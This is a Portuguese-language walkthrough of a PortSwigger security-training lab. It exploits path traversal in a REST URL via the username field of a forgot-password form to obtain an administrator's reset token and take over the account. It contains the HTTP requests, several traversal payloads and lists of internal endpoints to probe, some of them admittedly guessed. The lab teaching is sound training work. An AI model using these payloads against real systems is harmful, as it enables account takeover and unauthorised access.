# Lab 05 — Exploiting Server-Side Parameter Pollution in a REST URL

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/api-testing/server-side-parameter-pollution/lab-exploiting-server-side-parameter-pollution-in-rest-url  
**Categoria:** API Testing

## Objetivo
Explorar path traversal em URL REST para acessar endpoint privilegiado de reset de senha, obtendo o token de reset do administrador.

## Vulnerabilidade
O endpoint `POST /forgot-password` repassa o valor de `username` como segmento de uma URL REST para uma API interna (ex: `/internal-api/users/NOME/reset`). Sem sanitização de path traversal, o atacante pode injetar `../` para navegar para outros endpoints da API interna, acessando funcionalidades não expostas publicamente ou manipulando qual endpoint é acessado.

## Passos para resolver
1. Dispare reset de senha para `administrator`. Capture `POST /forgot-password`.
2. Observe que a aplicação faz requisição interna usando URL REST com o username.
3. **Teste path traversal:**
   ```
   username=foobar/../administrator
   ```
   Resposta diferente do "user not found" padrão — servidor aceita path traversal.
4. **Confirmar traversal com usuário inválido:**
   ```
   username=foobar/../invalid
   ```
   Erro "User not found" — confirma que o traversal é processado.
5. **Usar traversal para acessar endpoint diferente:**
   ```
   username=foobar/../v1/users/administrator/passwordReset
   ```
6. Extraia o token e acesse o endpoint de reset.
7. Defina nova senha para o administrador, faça login e delete `carlos`.

## Payload / Script

**Teste básico de path traversal:**
```
POST /forgot-password HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=foobar/../administrator
```

**Confirmar traversal (usuário inválido deve dar "not found"):**
```
username=foobar/../invalid
```

**Acessar endpoint privilegiado via traversal:**
```
username=foobar/../v1/users/administrator/passwordReset
```

**Variações para explorar estrutura da API interna:**
```
username=foobar/../../administrator
username=administrator/../admin/reset
username=foobar/../users/administrator?reset=true
```

**Após obter token — acesso ao formulário de reset:**
```
GET /forgot-password?reset_token=TOKEN_EXTRAIDO HTTP/2
```

**Endpoints internos a explorar:**
```
/api
/api/v1
/internal-api/reset
/internal-api/users
```

## Por que funciona
A API interna da aplicação provavelmente segue estrutura REST:
```
GET /internal-api/users/{username}/reset → retorna/envia token de reset
```
A aplicação externa constrói a URL inserindo o username diretamente no path:
```
/internal-api/users/administrator/reset
```
Ao injetar `foobar/../v1/users/administrator/passwordReset`, a URL se torna:
```
/internal-api/users/foobar/../v1/users/administrator/passwordReset
```
O servidor normaliza o path: `foobar/..` cancela o `foobar`, resultando em:
```
/internal-api/users/v1/users/administrator/passwordReset
```
Isso pode acessar um endpoint diferente da API interna que não estava exposto, ou um endpoint com parâmetros diferentes que retornam o token diretamente na resposta em vez de enviá-lo por email.
